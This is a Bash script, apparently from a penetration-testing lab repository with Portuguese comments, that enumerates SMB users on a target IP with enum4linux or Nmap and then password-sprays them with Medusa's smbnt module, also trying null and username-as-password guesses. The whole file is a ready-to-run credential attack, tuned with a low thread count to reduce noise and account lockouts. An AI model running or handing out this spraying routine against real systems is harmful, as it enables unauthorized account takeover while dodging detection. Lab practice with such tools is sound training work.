#!/usr/bin/env bash
# ==============================================================================
# 04_smb_enum_and_spray.sh - Enumeração de usuários SMB e Password Spraying
# Uso: ./04_smb_enum_and_spray.sh <IP_ALVO>
# ==============================================================================
set -euo pipefail

TARGET_IP="${1:-}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(dirname "$SCRIPT_DIR")"
USERS_FILE="$REPO_ROOT/wordlists/users.txt"
SPRAY_PASS_FILE="$REPO_ROOT/wordlists/spray_passwords.txt"

if [[ -z "$TARGET_IP" ]]; then
  echo "Uso: $0 <IP_ALVO>"
  echo "Exemplo: $0 192.168.56.102"
  exit 1
fi

echo "[*] Etapa 1: Enumerando usuários SMB com enum4linux..."
if command -v enum4linux >/dev/null 2>&1; then
  enum4linux -U "$TARGET_IP" | tee "$REPO_ROOT/smb_enum_output.txt" || true
else
  echo "[!] enum4linux não encontrado; tentando Nmap smb-enum-users..."
  nmap -p 139,445 --script smb-enum-users "$TARGET_IP"
fi

echo ""
echo "[*] Etapa 2: Executando Password Spraying no módulo smbnt do Medusa..."
echo "[*] Estratégia: poucas senhas testadas contra múltiplos usuários (-t 2 para reduzir ruído/bloqueios)."

# -M smbnt: módulo SMB/NTLM do Medusa
# -e ns: testa senha nula (n) e senha igual ao usuário (s), além da lista
medusa -h "$TARGET_IP" \
  -U "$USERS_FILE" \
  -P "$SPRAY_PASS_FILE" \
  -M smbnt \
  -e ns \
  -t 2
